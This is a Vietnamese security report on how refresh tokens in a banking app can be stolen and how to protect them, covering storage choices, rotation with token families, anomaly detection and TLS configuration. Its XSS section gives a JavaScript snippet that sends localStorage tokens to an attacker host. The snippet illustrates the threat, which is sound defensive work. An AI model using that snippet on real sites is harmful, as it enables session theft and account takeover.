# BÁO CÁO PHÂN TÍCH RỦI RO & CHIẾN LƯỢC BẢO VỆ REFRESH TOKEN

**Dự án:** Ứng dụng tài chính ngân hàng – Rikkei Academy
**Người thực hiện:** Chuyên gia bảo mật
**Ngày:** 07/06/2026

---

## MỤC LỤC

1. [Tổng quan kiến trúc xác thực](#1-tổng-quan-kiến-trúc-xác-thực)
2. [Phân tích kịch bản tấn công](#2-phân-tích-kịch-bản-tấn-công)
3. [Hậu quả khi Refresh Token bị lộ](#3-hậu-quả-khi-refresh-token-bị-lộ)
4. [Đánh giá cơ chế Revoke Token hiện tại](#4-đánh-giá-cơ-chế-revoke-token-hiện-tại)
5. [Chiến lược bảo vệ nâng cao](#5-chiến-lược-bảo-vệ-nâng-cao)
6. [Kết luận & Khuyến nghị](#6-kết-luận--khuyến-nghị)

---

## 1. Tổng quan kiến trúc xác thực

### 1.1. Cơ chế hoạt động

Ứng dụng sử dụng mô hình xác thực hai lớp token:

| Thành phần | Đặc điểm | Vòng đời |
|-----------|---------|---------|
| **Access Token** | JWT ngắn hạn, chứa thông tin người dùng + quyền hạn | 15–30 phút |
| **Refresh Token** | Chuỗi dài hạn, dùng để cấp Access Token mới | 7–30 ngày |

**Luồng hoạt động:**
1. Người dùng đăng nhập → Server trả về Access Token + Refresh Token
2. Client gửi Access Token trong header `Authorization: Bearer <token>`
3. Khi Access Token hết hạn → Client gửi Refresh Token tới endpoint `/refresh` để nhận Access Token mới
4. Server xác thực Refresh Token → Cấp Access Token mới (và có thể cấp Refresh Token mới)

### 1.2. Vai trò quan trọng trong ứng dụng ngân hàng

Trong lĩnh vực tài chính ngân hàng, yêu cầu bảo mật thuộc mức cao nhất:
- **Access Token** bảo vệ các giao dịch nhạy cảm (chuyển tiền, xem số dư, thay đổi thông tin)
- **Refresh Token** là "chìa khóa vạn năng" – nếu bị lộ, kẻ tấn công có thể liên tục làm mới Access Token mà không cần thông tin đăng nhập gốc

---

## 2. Phân tích kịch bản tấn công

### 2.1. Kịch bản 1: Tấn công Cross-Site Scripting (XSS) – Đánh cắp từ LocalStorage

**Mô tả:**
- Kẻ tấn công chèn mã JavaScript độc hại vào ứng dụng qua form nhập liệu, comment, hoặc URL
- Script thực thi trên trình duyệt nạn nhân và truy cập `localStorage.getItem('refreshToken')`
- Refresh Token được gửi về server của kẻ tấn công qua kênh HTTP bên ngoài

**Cách thực hiện:**
```javascript
// Script độc hại injected qua XSS
fetch('https://attacker.com/steal', {
    method: 'POST',
    body: JSON.stringify({
        refreshToken: localStorage.getItem('refresh_token'),
        accessToken: localStorage.getItem('access_token')
    })
});
```

**Mức độ nghiêm trọng:** **CỰC KỲ CAO**
- Token tồn tại trong LocalStorage đến khi bị xóa thủ công
- JavaScript từ bất kỳ nguồn nào cũng có thể đọc được
- Cookie có flag `HttpOnly` không thể bị đọc bởi JavaScript → LocalStorage không có cơ chế bảo vệ tương đương

### 2.2. Kịch bản 2: Tấn công Man-in-the-Middle (MITM) – Đánh chặn trên đường truyền

**Mô tả:**
- Kẻ tấn công chiếm quyền kiểm soát kênh truyền thông (Wi-Fi giả mạo, proxy trung gian, router bị tấn công)
- Khi client gửi Refresh Token đến endpoint `/refresh`, kẻ tấn công chặn bắt gói tin HTTP
- Dù sử dụng HTTPS, nếu cấu hình SSL/TLS không đúng (certificate không hợp lệ, outdated protocol), kẻ tấn công vẫn giải mã được

**Mức độ nghiêm trọng:** **CAO**
- Đặc biệt nguy hiểm trên môi trường mạng công cộng (Wi-Fi quán cà phê, sân bay)
- Có thể thu thập đồng thời Access Token và Refresh Token trong một lần chặn bắt

### 2.3. Kịch bản 3: Lưu trữ không an toàn trên Client – SessionStorage

**Mô tả:**
- Developer lưu Refresh Token trong `sessionStorage` với suy nghĩ "an toàn hơn LocalStorage"
- Tuy nhiên, sessionStorage vẫn hoàn toàn có thể bị truy cập qua JavaScript
- Điểm yếu đặc biệt: tab/window khác trên cùng domain có thể tương tác qua `postMessage()` hoặc cửa sổ popup

**Mức độ nghiêm trọng:** **CAO**
- Cùng chung rủi ro XSS như LocalStorage
- Token bị mất khi đóng tab → ảnh hưởng trải nghiệm người dùng
- Không có lợi thế bảo mật đáng kể so với LocalStorage

### 2.4. Kịch bản 4: Tấn công CSRF kết hợp với Cookie storage

**Mô tả:**
- Nếu Refresh Token được lưu trong Cookie (dù là HttpOnly) nhưng không có biện pháp CSRF bảo vệ
- Kẻ tấn công tạo form/request giả mạo từ website độc hại
- Trình duyệt tự động đính kèm cookie → endpoint `/refresh` được gọi trái phép
- Dù kẻ tấn công không đọc được token, họ vẫn có thể lợi dụng cookie để làm mới token

**Mức độ nghiêm trọng:** **TRUNG BÌNH – CAO** (phụ thuộc vào cấu hình Cookie)

### 2.5. Kịch bản 5: Rò rỉ qua Server-Side Logging / Error Handling

**Mô tả:**
- Refresh Token được ghi vào log server qua các thông báo lỗi hoặc debug
- Nhân viên nội bộ hoặc hacker truy cập được log server
- Token bị lộ qua hệ thống log aggregation (ELK, Splunk, CloudWatch)

**Mức độ nghiêm trọng:** **CAO**
- Rủi ro từ insider threat
- Dữ liệu log thường được giữ trong thời gian dài, ít được kiểm soát truy cập chặt chẽ

---

## 3. Hậu quả khi Refresh Token bị lộ

### 3.1. Duy trì truy cập trái phép kéo dài

Khi Refresh Token bị đánh cắp, kẻ tấn công có thể vận hành theo quy trình sau:

```
Thời điểm T0: Token bị đánh cắp
Thời điểm T1: Access Token hiện tại hết hạn
Thời điểm T2: Kẻ tấn công gọi POST /refresh với Refresh Token bị đánh cắp → Nhận Access Token mới
Thời điểm T3-Tn: Lặp lại quy trình mỗi khi Access Token hết hạn
Thời điểm Tx (7-30 ngày sau): Refresh Token hết hạn tự nhiên
```

**Trong suốt thời gian này:**
- Người dùng hợp pháp vẫn đăng nhập bình thường → Không có dấu hiệu bất thường
- Cả hai phiên (hợp pháp và tấn công) cùng tồn tại song song
- Server không thể phân biệt đâu là request hợp lệ

### 3.2. Các hậu quả cụ thể trong ngữ cảnh ngân hàng

| Hậu quả | Mô tả | Thiệt hại tiềm tàng |
|---------|-------|---------------------|
| **Giao dịch trái phép** | Chuyển tiền, thanh toán hóa đơn | Mất tiền trực tiếp |
| **Đánh cắp dữ liệu** | Xem lịch sử giao dịch, thông tin cá nhân | Rò rỉ thông tin nhạy cảm |
| **Chiếm quyền tài khoản** | Đổi mật khẩu, số điện thoại, email | Mất hoàn toàn quyền kiểm soát |
| **Giả mạo danh tính** | Sử dụng thông tin cho vay, mở thẻ tín dụng | Nợ xấu, ảnh hưởng lịch sử tín dụng |
| **Tổn hại uy tín ngân hàng** | Mất niềm tin khách hàng | Thiệt hại thương hiệu dài hạn |

### 3.3. Vấn nạn "Replay Attack" không thể phát hiện

Điểm nguy hiểm nhất: Nếu cơ chế quản lý token chỉ dựa trên **danh sách đen (blacklist)** và server không theo dõi **token family** hay **token rotation**:

- Kẻ tấn công đánh cắp Token A ở thời điểm T0
- Người dùng hợp pháp vẫn dùng Token A bình thường
- Server không thể biết Token A đã bị lộ
- Cả hai bên cùng sử dụng Token A đến khi hết hạn
- Kẻ tấn công có thời gian dài (7-30 ngày) để khai thác

---

## 4. Đánh giá cơ chế Revoke Token hiện tại

### 4.1. Mô tả cơ chế Revoke Token truyền thống

Cơ chế Revoke Token điển hình hoạt động như sau:

1. **Server duy trì danh sách đen (blacklist)** – danh sách các token đã bị thu hồi
2. **Endpoint `POST /revoke`** – cho phép người dùng hoặc admin thu hồi token
3. **Kiểm tra trước mỗi request** – server kiểm tra token có trong blacklist không
4. **Lưu trữ** – blacklist thường được lưu trong database hoặc Redis

```
// Pseudo-code của cơ chế Revoke Token
function validateRefreshToken(token) {
    if (blacklist.contains(token)) {
        throw new TokenRevokedException();
    }
    if (token.isExpired()) {
        throw new TokenExpiredException();
    }
    return decodeAndValidate(token);
}

function revokeToken(token) {
    blacklist.add(token);
    logEvent("TOKEN_REVOKED", token);
}
```

### 4.2. Đánh giá hiệu quả

**Ưu điểm:**
- Cho phép người dùng chủ động thu hồi phiên đăng nhập
- Triển khai đơn giản, dễ hiểu
- Phù hợp với kịch bản cơ bản: "Tôi mất điện thoại, hãy đăng xuất tôi khỏi tất cả thiết bị"

**Nhược điểm và hạn chế nghiêm trọng:**

#### 4.2.1. Lỗ hổng thời gian (Race Condition)

Đây là điểm yếu chết người của cơ chế Revoke Token đơn thuần:

```
Thời gian:
T0: Kẻ tấn công đánh cắp Refresh Token (RT_original)
T1: Kẻ tấn công gửi request: POST /refresh { refreshToken: RT_original }
T2: Server tạo Access Token mới + Refresh Token mới (RT_new) và trả về
T3: Người dùng hợp pháp phát hiện và yêu cầu /revoke RT_original
T4: Server thêm RT_original vào blacklist
T5: Kẻ tấn công dùng RT_new (đã được cấp trước khi revoke) → tiếp tục truy cập
```

**Vấn đề:** Kẻ tấn công chỉ cần sử dụng token bị lộ **một lần duy nhất trước khi bị thu hồi** là đã có được Refresh Token hoàn toàn mới, không nằm trong blacklist.

#### 4.2.2. Không phát hiện được token bị lộ

Cơ chế Revoke Token chỉ hoạt động khi **có người yêu cầu thu hồi**. Nếu:
- Người dùng không biết tài khoản đã bị xâm phạm
- Kẻ tấn công chỉ đọc dữ liệu, không thực hiện hành động bị phát hiện
- Token bị lộ từ backend (log, database bị đánh cắp)

→ Không có trigger nào để kích hoạt revoke → Token vẫn có hiệu lực đến khi hết hạn tự nhiên

#### 4.2.3. Blacklist phình to không kiểm soát

- Với hệ thống hàng triệu người dùng, blacklist có thể chứa hàng tỷ entry
- Mỗi request cần kiểm tra token trong blacklist → tra cứu O(n) hoặc O(log n)
- Cần cơ chế dọn dẹp (cleanup) blacklist thường xuyên
- Tốn bộ nhớ (Redis) hoặc I/O (Database)

#### 4.2.4. Không xử lý được tình huống token family

Khi một token được refresh, token cũ và token mới có **quan hệ cha-con**. Cơ chế Revoke thông thường không lưu trữ mối quan hệ này, dẫn đến:
- Không thể "thu hồi theo cây" – nghĩa là nếu token cha bị lộ, tất cả token con (đã được refresh từ token cha) vẫn hợp lệ
- Kẻ tấn công có thể tạo ra nhiều thế hệ token mà không bị phát hiện

---

## 5. Chiến lược bảo vệ nâng cao

### 5.1. Chiến lược 1: Lưu trữ token an toàn – HTTP-Only SameSite Cookies

#### Mô tả
Thay vì lưu Refresh Token trong LocalStorage/SessionStorage, sử dụng **HTTP-Only Cookie** với các thuộc tính bảo mật:

```http
Set-Cookie: refresh_token=<token>; HttpOnly; Secure; SameSite=Strict; Path=/api/refresh; Max-Age=2592000
```

| Thuộc tính | Giá trị | Tác dụng |
|-----------|---------|---------|
| `HttpOnly` | Bật | JavaScript không thể đọc được token → Chống XSS |
| `Secure` | Bật | Chỉ gửi qua HTTPS → Chống MITM |
| `SameSite=Strict` | Strict | Không gửi cookie với request từ site khác → Chống CSRF |
| `Path=/api/refresh` | Hạn chế | Cookie chỉ gửi đến đúng endpoint refresh |
| `Max-Age=2592000` | 30 ngày | Tương ứng thời gian sống của Refresh Token |

#### Phân tích rủi ro so sánh

| Phương thức lưu trữ | Chống XSS | Chống CSRF | Chống MITM | JavaScript access |
|--------------------|-----------|-----------|-----------|------------------|
| **LocalStorage** | ❌ | ✅ (tự gửi) | ✅ (HTTPS) | ✅ Có thể đọc |
| **SessionStorage** | ❌ | ✅ (tự gửi) | ✅ (HTTPS) | ✅ Có thể đọc |
| **Cookie HttpOnly + Secure + SameSite** | ✅ | ✅ | ✅ | ❌ Không thể |
| **Cookie HttpOnly (thiếu SameSite)** | ✅ | ⚠️ Dễ bị CSRF | ✅ | ❌ Không thể |

#### Hạn chế cần lưu ý
- Cookie có giới hạn kích thước (~4KB) – Refresh Token dạng JWT có thể vượt quá
- Không thể đọc token từ JavaScript để gửi qua header tùy chỉnh → Cần backend xử lý từ cookie
- Với ứng dụng mobile/native, cookie không phải lựa chọn tự nhiên → Cần lưu trong Keychain (iOS) / Keystore (Android)

### 5.2. Chiến lược 2: Rotating Refresh Token (Luân chuyển Refresh Token)

#### Nguyên lý hoạt động

**Khái niệm cốt lõi:** Mỗi lần Refresh Token được sử dụng để cấp Access Token mới, một **Refresh Token mới** cũng được tạo ra và **token cũ bị vô hiệu hóa ngay lập tức**.

```
Lần 1: Client dùng RT_1 → Server trả AT_mới + RT_2, RT_1 bị vô hiệu
Lần 2: Client dùng RT_2 → Server trả AT_mới + RT_3, RT_2 bị vô hiệu
...
```

#### Cơ chế "Token Family" & "Token Confirmation"

Mỗi Refresh Token thuộc về một **token family**:

```
Family ID: abc123
  ├── RT_1 (active → bị vô hiệu sau khi dùng)
  │    └── RT_2 (active → bị vô hiệu sau khi dùng)
  │         └── RT_3 (active → bị vô hiệu sau khi dùng)
  │              └── RT_4 (active → bị vô hiệu sau khi dùng)
```

**Phát hiện đánh cắp (Token Theft Detection) – Điểm mạnh nhất:**

Khi kẻ tấn công đánh cắp RT_2:
- Kẻ tấn công dùng RT_2 → Server tạo RT_3a (cho attacker), RT_2 bị vô hiệu
- Người dùng hợp pháp dùng RT_2 → Server phát hiện **RT_2 đã bị vô hiệu** → Đây là dấu hiệu bất thường!

**Phản ứng khi phát hiện:**
1. **Cách 1 (Mạnh):** Vô hiệu hóa toàn bộ token family → Buộc người dùng đăng nhập lại
2. **Cách 2 (Trung bình):** Xóa tất cả token ngoại trừ token vừa được cấp → Cảnh báo người dùng
3. **Cách 3 (Nhẹ):** Ghi log sự kiện, đánh dấu phiên cần xác thực lại cho giao dịch nhạy cảm

```sql
-- Bảng lưu Refresh Token với token family
CREATE TABLE refresh_tokens (
    id BIGINT PRIMARY KEY AUTO_INCREMENT,
    token_hash VARCHAR(256) NOT NULL,
    family_id VARCHAR(64) NOT NULL,
    user_id BIGINT NOT NULL,
    expires_at TIMESTAMP NOT NULL,
    is_revoked BOOLEAN DEFAULT FALSE,
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    device_info VARCHAR(256),
    ip_address VARCHAR(45),
    UNIQUE(token_hash),
    INDEX(family_id),
    INDEX(user_id)
);
```

#### Lợi ích chính

| Khía cạnh | Cơ chế cũ (Revoke) | Rotating Refresh Token |
|-----------|-------------------|----------------------|
| **Phát hiện token bị lộ** | Không tự động | Phát hiện khi token cũ được dùng lại |
| **Thời gian token sống** | Đến khi hết hạn hoặc bị revoke | Tối đa 1 chu kỳ refresh |
| **Race condition** | Có thể khai thác | Được xử lý (token bị vô hiệu ngay sau lần dùng đầu) |
| **Khả năng phục hồi** | Thủ công / liên hệ admin | Tự động vô hiệu family |

#### Thực thi trong Spring Boot (mô tả)

```java
// Pseudocode thể hiện logic xử lý
public TokenResponse refreshAccessToken(String oldRefreshToken) {
    RefreshTokenEntity storedToken = tokenRepository
        .findByTokenHash(hash(oldRefreshToken))
        .orElseThrow(() -> new InvalidTokenException());

    if (storedToken.isRevoked()) {
        // TOKEN ĐÃ BỊ DÙNG! Phát hiện đánh cắp!
        tokenRepository.revokeFamily(storedToken.getFamilyId());
        throw new TokenTheftDetectedException("Refresh token reuse detected");
    }

    // Vô hiệu token cũ
    storedToken.setRevoked(true);

    // Tạo token mới cùng family
    String newToken = generateSecureToken();
    RefreshTokenEntity newTokenEntity = new RefreshTokenEntity();
    newTokenEntity.setTokenHash(hash(newToken));
    newTokenEntity.setFamilyId(storedToken.getFamilyId());
    newTokenEntity.setUserId(storedToken.getUserId());

    tokenRepository.save(newTokenEntity);

    return new TokenResponse(createAccessToken(), newToken);
}
```

### 5.3. Chiến lược 3: Phát hiện bất thường & Xác thực bổ sung (Anomaly Detection & Step-up Authentication)

#### Đa dạng hóa dữ liệu theo dõi

Theo dõi các thông số sau cho mỗi Refresh Token session:

| Tham số | Mục đích | Hành vi bất thường |
|---------|---------|-------------------|
| **IP Address** | Phát hiện thay đổi vị trí | IP từ quốc gia khác trong 5 phút |
| **User-Agent** | Phát hiện thay đổi thiết bị | Windows → iOS trong cùng 1 phiên |
| **Geo-location** | Xác thực vị trí địa lý | Việt Nam → Nga trong 10 phút |
| **Thời gian hoạt động** | Phát hiện giờ bất thường | Đăng nhập 3h sáng, chưa từng trước đây |
| **Tần suất refresh** | Phát hiện refresh bất thường | 10 lần refresh trong 1 phút |
| **Dấu hiệu thiết bị** | Fingerprint thiết bị | Thay đổi đột ngột |

#### Chiến lược phản ứng theo cấp độ

```mermaid
graph TD
    A[Phát hiện bất thường] --> B{Đánh giá rủi ro}
    B -->|Thấp| C[Ghi log + Tiếp tục]
    B -->|Trung bình| D[Step-up Auth]
    B -->|Cao| E[Vô hiệu token family]
    B -->|Nghiêm trọng| F[Khóa tài khoản tạm thời]
    
    D --> G1[Yêu cầu OTP]
    D --> G2[Yêu cầu mật khẩu]
    D --> G3[Xác thực sinh trắc học]
    
    subgraph "Step-up Authentication"
        G1
        G2
        G3
    end
```

#### Các biện pháp Step-up Authentication

1. **OTP qua SMS/Email:** Khi phát hiện IP lạ hoặc thiết bị mới
2. **Xác thực đa yếu tố (MFA):** Yêu cầu nhập mã OTP từ Google Authenticator
3. **Xác thực sinh trắc học:** Vân tay, Face ID cho mobile banking
4. **Câu hỏi bảo mật:** Dành cho các giao dịch có giá trị lớn

#### Triển khai trong thực tế

```java
// Đánh giá mức độ tin cậy của request refresh
public SecurityAssessment assessRefreshRequest(String userId, 
                                                String ipAddress, 
                                                String userAgent,
                                                String deviceFingerprint) {
    SecurityAssessment assessment = new SecurityAssessment();
    
    UserProfile profile = userProfileService.getProfile(userId);
    
    // Kiểm tra IP
    if (!profile.getKnownIps().contains(ipAddress)) {
        assessment.addRisk("unknown_ip", RiskLevel.MEDIUM);
    }
    
    // Kiểm tra địa lý
    String country = geoIpService.lookupCountry(ipAddress);
    if (country != null && !profile.getHomeCountry().equals(country)) {
        assessment.addRisk("geo_anomaly", RiskLevel.HIGH);
    }
    
    // Kiểm tra tốc độ refresh
    int refreshCount = tokenUsageService
        .getRefreshCountInWindow(userId, Duration.ofMinutes(5));
    if (refreshCount > 5) {
        assessment.addRisk("high_refresh_rate", RiskLevel.HIGH);
    }
    
    return assessment;
}
```

### 5.4. Chiến lược 4: Bảo vệ khi truyền tải (Transport Security) & Token Binding

#### 5.4.1. mã hóa Refresh Token đầu cuối (End-to-End Encryption)

- Mã hóa Refresh Token bằng khóa public của client (RSA hoặc ECDH)
- Chỉ client mới có private key để giải mã
- Server lưu trữ token ở dạng đã mã hóa

#### 5.4.2. Token Binding (RFC 8471 – Token Binding over HTTP)

Liên kết Refresh Token với TLS session hoặc thiết bị cụ thể:

```
Mỗi Refresh Token được "ràng buộc" với một cặp khóa TLS duy nhất của client
Khi refresh: client phải chứng minh quyền sở hữu khóa TLS
Nếu kẻ tấn công đánh cắp token nhưng không có khóa TLS → Không thể refresh
```

**Ưu điểm:** Token bị đánh cắp hoàn toàn vô dụng nếu không có khóa TLS tương ứng.

#### 5.4.3. Cấu hình TLS nâng cao

```nginx
# Cấu hình TLS mạnh cho API server
ssl_protocols TLSv1.3 TLSv1.2;
ssl_ciphers 'ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384';
ssl_prefer_server_ciphers on;
ssl_session_cache shared:SSL:10m;
ssl_session_tickets off;
ssl_stapling on;
ssl_stapling_verify on;
```

### 5.5. Chiến lược 5: IP Whitelist / Blacklist & Device Fingerprinting

#### 5.5.1. IP Reputation & Geolocation Check

```java
// Kiểm tra danh tiếng IP trước khi cấp token mới
public IpReputation checkIpReputation(String ipAddress) {
    // Kiểm tra blacklist
    if (blacklistService.isBlacklisted(ipAddress)) {
        return IpReputation.MALICIOUS;
    }
    
    // Kiểm tra danh tiếng (các dịch vụ AbuseIPDB, VirusTotal, MaxMind)
    int abuseScore = externalIpReputationService.getScore(ipAddress);
    if (abuseScore > 80) {
        return IpReputation.SUSPICIOUS;
    }
    
    // Kiểm tra proxy/VPN/Tor
    if (vpnDetectionService.isVpnOrTor(ipAddress)) {
        return IpReputation.ANONYMOUS;
    }
    
    // Kiểm tra xem có trong whitelist không
    if (whitelistService.isWhitelisted(ipAddress)) {
        return IpReputation.TRUSTED;
    }
    
    return IpReputation.UNKNOWN;
}
```

#### 5.5.2. Device Fingerprinting

Tạo dấu vân tay thiết bị duy nhất từ:
- User-Agent + Accept headers
- Screen resolution, color depth
- Timezone
- WebGL/Vendor
- Fonts installed
- Canvas fingerprint

**Lưu trữ dấu vân tay cùng Refresh Token** để phát hiện khi token được dùng từ thiết bị khác.

### 5.6. Chiến lược 6: Refresh Token ngắn hạn + Silent Authentication

#### Mô tả
Rút ngắn thời gian sống của Refresh Token xuống còn **vài giờ thay vì vài tuần**, và sử dụng **Sliding Session**:

```yaml
# Cấu hình thời gian sống theo mức độ rủi ro
refresh-token:
  default: 24h
  remember-me: 7d
  high-security-feature: 1h
  suspicious-activity: 15min
```

Kết hợp với **Silent Authentication**:
- Dùng **iframe + cookie session** của identity provider (IDP)
- Khi refresh token hết hạn, backend dùng session cookie IDP để xác thực lại
- Người dùng không cần nhập lại mật khẩu nếu vẫn còn session IDP

---

## 6. Kết luận & Khuyến nghị

### 6.1. Tổng hợp các chiến lược bảo vệ

| # | Chiến lược | Mức độ ưu tiên | Độ phức tạp | Tác động UX |
|---|-----------|---------------|------------|------------|
| 1 | HTTP-Only SameSite Cookie | **CẤP THIẾT** | Thấp | Không |
| 2 | Rotating Refresh Token | **CẤP THIẾT** | Trung bình | Không |
| 3 | Phát hiện bất thường | **CAO** | Cao | Tối thiểu (step-up) |
| 4 | Transport Security (TLS 1.3, Token Binding) | CAO | Trung bình | Không |
| 5 | IP Whitelist + Device Fingerprint | CAO | Cao | Có thể ảnh hưởng |
| 6 | Refresh Token ngắn hạn + Silent Auth | TRUNG BÌNH | Trung bình | Tích cực |

### 6.2. Lộ trình triển khai khuyến nghị

#### Giai đoạn 1 – Cơ bản (Ngay lập tức)
- Chuyển Refresh Token từ LocalStorage sang HTTP-Only Secure SameSite Cookie
- Cấu hình TLS 1.3, tắt các giao thức cũ
- Xóa log không chứa token, thêm sanitization ở tất cả log point

#### Giai đoạn 2 – Rotation (1-2 tuần)
- Triển khai Rotating Refresh Token với token family
- Xây dựng cơ sở dữ liệu lưu trữ token với hashing
- Thêm cơ chế phát hiện reuse token → vô hiệu family

#### Giai đoạn 3 – Phát hiện & Phản ứng (2-4 tuần)
- Xây dựng hệ thống phát hiện bất thường (geo, IP, device)
- Triển khai Step-up Authentication (OTP, MFA)
- Thiết lập Alerting & Incident Response

#### Giai đoạn 4 – Nâng cao (1-2 tháng)
- Device Fingerprinting
- Token Binding với TLS session
- Machine Learning phát hiện hành vi bất thường

### 6.3. Kiểm tra bảo mật định kỳ

| Loại kiểm tra | Tần suất | Mục đích |
|--------------|---------|---------|
| Penetration Testing | Hàng tháng | Phát hiện lỗ hổng mới |
| Code Review bảo mật | Mỗi release | Đảm bảo token handling đúng |
| Audit log review | Hàng tuần | Phát hiện bất thường |
| Dependency scan | Liên tục | Phát hiện CVE mới |
| Red Team exercise | Hàng quý | Mô phỏng tấn công thực tế |

### 6.4. Nguyên tắc vàng

> **"Assume breach, verify every request."**
> Không bao giờ tin tưởng bất kỳ token nào chỉ vì nó đến từ một client đã từng được xác thực.

1. **Luôn mã hóa khi lưu trữ và truyền tải** – Không plaintext token anywhere
2. **Luân chuyển thường xuyên** – Giảm thiểu thiệt hại nếu token bị lộ
3. **Phát hiện và phản ứng tự động** – Không chờ người dùng báo cáo
4. **Phòng thủ theo chiều sâu (Defense in Depth)** – Nhiều lớp bảo vệ chồng lên nhau
5. **Zero Trust** – Không tin tưởng bất kỳ request nào, kiểm tra tất cả

---

## PHỤ LỤC

### A. So sánh các phương thức lưu trữ token

| Tiêu chí | LocalStorage | SessionStorage | Cookie HttpOnly | Cookie SameSite Strict |
|---------|-------------|---------------|----------------|----------------------|
| Dung lượng | ~10MB | ~10MB | ~4KB | ~4KB |
| JavaScript access | ✅ | ✅ | ❌ | ❌ |
| Tự động gửi | ❌ | ❌ | ✅ (đúng path) | ✅ (đúng path) |
| Chống XSS | ❌ | ❌ | ✅ | ✅ |
| Chống CSRF | ✅ (manual) | ✅ (manual) | ❌ | ✅ |
| Tồn tại khi đóng tab | ✅ | ❌ | ✅ | ✅ |
| Phù hợp mobile native | ⚠️ | ❌ | ❌ | ❌ |

### B. Cấu hình Spring Boot Security khuyến nghị

```java
// Cấu hình Cookie cho Refresh Token
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .csrf(csrf -> csrf
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
                .ignoringRequestMatchers("/api/auth/**")
            )
            .sessionManagement(session -> session
                .sessionCreationPolicy(SessionCreationPolicy.STATELESS)
            )
            .exceptionHandling(ex -> ex
                .authenticationEntryPoint(new BearerTokenAuthenticationEntryPoint())
            )
            .addFilterBefore(new JwtAuthenticationFilter(), 
                UsernamePasswordAuthenticationFilter.class);
        
        return http.build();
    }
}
```

### C. Tài liệu tham khảo

1. RFC 6749 – The OAuth 2.0 Authorization Framework
2. RFC 7519 – JSON Web Token (JWT)
3. RFC 8471 – Token Binding over HTTP
4. OWASP – JSON Web Token Cheat Sheet
5. OWASP – Session Management Cheat Sheet
6. NIST SP 800-63B – Digital Identity Guidelines
7. Auth0 – Refresh Token Rotation Best Practices
8. Spring Security Reference Documentation – OAuth 2.0 Resource Server / Client

---

*Báo cáo hoàn thành – Phân tích bảo mật Refresh Token cho ứng dụng tài chính ngân hàng.*
